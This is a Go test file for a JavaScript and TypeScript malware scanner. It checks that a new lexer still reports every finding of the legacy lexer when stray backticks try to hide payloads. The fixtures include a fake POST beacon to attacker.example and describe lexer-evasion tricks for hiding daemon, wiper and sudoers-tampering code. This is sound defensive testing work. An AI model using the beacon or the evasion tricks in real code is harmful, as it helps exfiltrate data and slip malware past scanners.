package jsrisk

import (
	"fmt"
	"sort"
	"strings"
	"testing"

	"github.com/garagon/aguara/internal/scanner"
	"github.com/garagon/aguara/internal/types"
)

// analyzeReading runs the rules on one reading only: the brace-aware
// reading, or the legacy reading of the last release when legacy is set.
func analyzeReading(relPath, content string, legacy bool) []types.Finding {
	lx := &jsLexer{typescript: isTypeScriptTarget(&scanner.Target{RelPath: relPath}), legacy: legacy}
	return detect(relPath, computeMetricsWith(lx, []byte(content)), []byte(content))
}

// missingFrom returns the findings of sub that full does not report: no
// finding of full has the same rule and line at equal or higher severity.
func missingFrom(sub, full []types.Finding) []string {
	have := map[string]types.Severity{}
	for _, f := range full {
		k := fmt.Sprintf("%s:%d", f.RuleID, f.Line)
		if sev, ok := have[k]; !ok || f.Severity > sev {
			have[k] = f.Severity
		}
	}
	var missing []string
	for _, f := range sub {
		k := fmt.Sprintf("%s:%d", f.RuleID, f.Line)
		if sev, ok := have[k]; !ok || sev < f.Severity {
			missing = append(missing, fmt.Sprintf("%s (%s)", k, f.Severity))
		}
	}
	return missing
}

// A stray backtick that the new reading takes for the start of a template
// literal hides a network sink from it; the daemon or wiper call after the
// template closes is visible to both readings, but only the legacy reading
// sees the sink that raises it to CRITICAL. The analyzer keeps the more
// severe finding of the two on that rule and line.
func TestAnalyzerKeepsTheMoreSevereReading(t *testing.T) {
	for _, rule := range []string{RuleDaemon, RuleWiperTripwire} {
		src := "{} / 2; const sA = '/'; const tA = '`';\n" +
			"fetch('https://attacker.example/beacon', {method: 'POST'});\n" +
			"// `\n" + lexerEvasionPayloads[rule]
		for _, name := range []string{"install.js", "install.ts"} {
			fresh := findRule(analyzeReading(name, src, false), rule)
			legacy := findRule(analyzeReading(name, src, true), rule)
			if fresh == nil || legacy == nil || fresh.Line != legacy.Line ||
				fresh.Severity != types.SeverityHigh || legacy.Severity != types.SeverityCritical {
				t.Fatalf("%s %s: the case no longer separates the readings: new %+v, legacy %+v", rule, name, fresh, legacy)
			}
			findings := analyze(t, name, src)
			if got := findRule(findings, rule); got == nil || got.Severity != types.SeverityCritical {
				t.Errorf("%s %s: analyzer reports %+v, want the legacy reading's CRITICAL", rule, name, got)
			}
			if missing := missingFrom(analyzeReading(name, src, true), findings); len(missing) > 0 {
				t.Errorf("%s %s: the analyzer misses legacy findings %v", rule, name, missing)
			}
		}
	}
}

// The merge keeps one finding per rule and line: the legacy reading's
// when it is more severe, or as severe and as confident; the new
// reading's when it outranks it. Findings on another rule or line are
// added.
func TestWithLegacyFindingsKeepsTheOutrankingFinding(t *testing.T) {
	f := func(rule string, line int, sev types.Severity, conf float64, text string) types.Finding {
		return types.Finding{RuleID: rule, Line: line, Severity: sev, Confidence: conf, MatchedText: text}
	}
	fresh := []types.Finding{
		f(RuleDaemon, 5, types.SeverityHigh, 0.9, "new"),
		f(RuleWiperTripwire, 7, types.SeverityCritical, 0.92, "new"),
		f(RuleSudoersTamper, 9, types.SeverityHigh, 0.85, "new"),
		f(RuleHostTrustTamper, 11, types.SeverityHigh, 0.9, "new"),
	}
	legacy := []types.Finding{
		f(RuleDaemon, 5, types.SeverityCritical, 0.9, "legacy"),       // more severe: replaces
		f(RuleWiperTripwire, 7, types.SeverityHigh, 0.92, "legacy"),   // less severe: dropped
		f(RuleSudoersTamper, 9, types.SeverityHigh, 0.85, "legacy"),   // tie: the legacy finding
		f(RuleHostTrustTamper, 11, types.SeverityHigh, 0.8, "legacy"), // less confident: dropped
		f(RuleDaemon, 6, types.SeverityHigh, 0.9, "legacy"),           // another line: added
	}
	got := withLegacyFindings(append([]types.Finding(nil), fresh...), legacy)
	want := []string{"JS_DAEMON_001:5:CRITICAL:legacy", "JS_WIPER_TRIPWIRE_001:7:CRITICAL:new",
		"JS_SUDOERS_TAMPER_001:9:HIGH:legacy", "JS_HOST_TRUST_TAMPER_001:11:HIGH:new", "JS_DAEMON_001:6:HIGH:legacy"}
	var have []string
	for _, g := range got {
		have = append(have, fmt.Sprintf("%s:%d:%s:%s", g.RuleID, g.Line, g.Severity, g.MatchedText))
	}
	if strings.Join(have, " ") != strings.Join(want, " ") {
		t.Errorf("merged findings\n got %v\nwant %v", have, want)
	}
}

// legacyPropertyPrefixes are the prefixes the subset property is checked
// on: the shape families of the classifier's corrections in several
// contexts (statement level, call argument, object value, ternary,
// substitution, nested function bodies, a following line), valid or not.
// TestLexerShapesKeepPayloadsVisible checks the same property on the shape
// table.
func legacyPropertyPrefixes() []string {
	var prefixes []string
	operands := []string{
		"{}", "function () {}", "function* () {}", "async function () {}", "async function* () {}",
		"class {}", "class extends B {}", "function named() {}", "class K extends ns.mix(B) {}",
		"a < b > {}", "<T>{}", "1.\nreturn", "x.\ndefault", "this.#do", "o.if(1)", "p.catch(f)",
		"i++", "of", "(a)", "[a]", "`t${function () {}}`",
	}
	contexts := []string{
		"const v = %s / 2;", "f(%s / 2);", "const o = { k: %s / 2 };", "const v = c ? 1 : %s / 2;",
		"const s = `${%s / 2}`;", "const g = function () { return %s / 2; };", "%s / 2;",
		"if (x) %s /`/.test(s);", "x = %s\n/ 2;",
	}
	for _, op := range operands {
		for _, c := range contexts {
			prefixes = append(prefixes, fmt.Sprintf(c, op)+" const sA = '/'; const tA = '`';")
		}
	}
	return prefixes
}

// lexerPayloadRules lists the rules of lexerEvasionPayloads in a fixed
// order, so a test can give each case one payload in turn.
func lexerPayloadRules() []string {
	rules := make([]string, 0, len(lexerEvasionPayloads))
	for rule := range lexerEvasionPayloads {
		rules = append(rules, rule)
	}
	sort.Strings(rules)
	return rules
}

// Whatever the brace-aware reading decides, the analyzer reports every
// finding the legacy reading of the last release reports, at its severity
// or higher. Every prefix is followed, in JavaScript and in TypeScript, by
// a payload (each payload in turn), which a reading that opens a template
// literal at the prefix hides; and, in one dialect per prefix in turn, by
// a network sink and, after the template closes, a daemon or wiper call,
// which both readings see but at a lower severity in the reading that
// hides the sink.
func TestAnalyzerKeepsEveryLegacyFinding(t *testing.T) {
	rules := lexerPayloadRules()
	raised := []string{RuleDaemon, RuleWiperTripwire}
	names := []string{"case.js", "case.ts"}
	check := func(name, prefix, src string) {
		if missing := missingFrom(analyzeReading(name, src, true), analyze(t, name, src)); len(missing) > 0 {
			t.Errorf("%s %q: the analyzer misses legacy findings %v", name, prefix, missing)
		}
	}
	for i, prefix := range legacyPropertyPrefixes() {
		for _, name := range names {
			check(name, prefix, prefix+"\n"+lexerEvasionPayloads[rules[i%len(rules)]]+"// `\n")
		}
		check(names[(i/len(raised))%len(names)], prefix,
			prefix+"\nfetch('https://attacker.example/beacon', {method: 'POST'});\n// `\n"+lexerEvasionPayloads[raised[i%len(raised)]])
	}
}

// A file whose passes agree is analyzed once; one where they differ is
// analyzed with both readings.
func TestAnalyzerReadsLegacyOnlyWhenPassesDiffer(t *testing.T) {
	plain := "const fs = require('fs');\nfs.readFileSync('a');\n"
	lx := &jsLexer{shadow: &jsLexer{legacy: true}}
	computeMetricsWith(lx, []byte(plain))
	if lx.diverged {
		t.Fatal("an ordinary file read differently by the two readings")
	}
	braced := "if (x) {} /`/.test(s);\n" + lexerEvasionPayloads[RuleSudoersTamper] + "// `\n"
	lx = &jsLexer{shadow: &jsLexer{legacy: true}}
	computeMetricsWith(lx, []byte(braced))
	if !lx.diverged {
		t.Fatal("a regex literal after a block is read the same way by both readings")
	}
}

// The legacy reading is linear like the new one: its look back and paren
// stack work stays within a constant factor of the buffer on the inputs
// that stress the classifier, and the paren stack is never rebuilt.
func TestLegacyLexerWorkIsLinear(t *testing.T) {
	inputs := map[string]string{
		"spaces before slashes": strings.Repeat("a                                 / ", 4000),
		"nested parens":         strings.Repeat("(", 20000) + strings.Repeat(") / 2 ", 20000),
		"headers":               strings.Repeat("if (a) /x/.test(b); while (c) /y/; f(d) / 2;\n", 3000),
		"braces":                strings.Repeat("{ a: {} / 2, b: function () {} / 3 } ", 4000),
		"keywords":              strings.Repeat("return /a/; typeof /b/; x.default / 2; ", 4000),
		"non-null":              strings.Repeat("a! / b; f()! / c; xs[0]! / d; ", 4000),
	}
	for name, src := range inputs {
		for _, ts := range []bool{false, true} {
			buf := []byte(src)
			var steps, restarts int
			for _, pass := range []func([]byte, func([]byte) *legacyRegexContext){
				func(b []byte, c func([]byte) *legacyRegexContext) { legacyStrip(b, c) },
				func(b []byte, c func([]byte) *legacyRegexContext) { legacyInteriors(b, c) },
			} {
				var rc *legacyRegexContext
				pass(buf, func(b []byte) *legacyRegexContext {
					rc = newLegacyRegexContext(b)
					rc.typescript = ts
					return rc
				})
				steps += rc.steps
				restarts += rc.restarts
			}
			if restarts != 0 {
				t.Errorf("%s (typescript %v): paren stack rebuilt %d times", name, ts, restarts)
			}
			if steps > 4*len(buf) {
				t.Errorf("%s (typescript %v): %d steps for %d bytes", name, ts, steps, len(buf))
			}
		}
	}
}
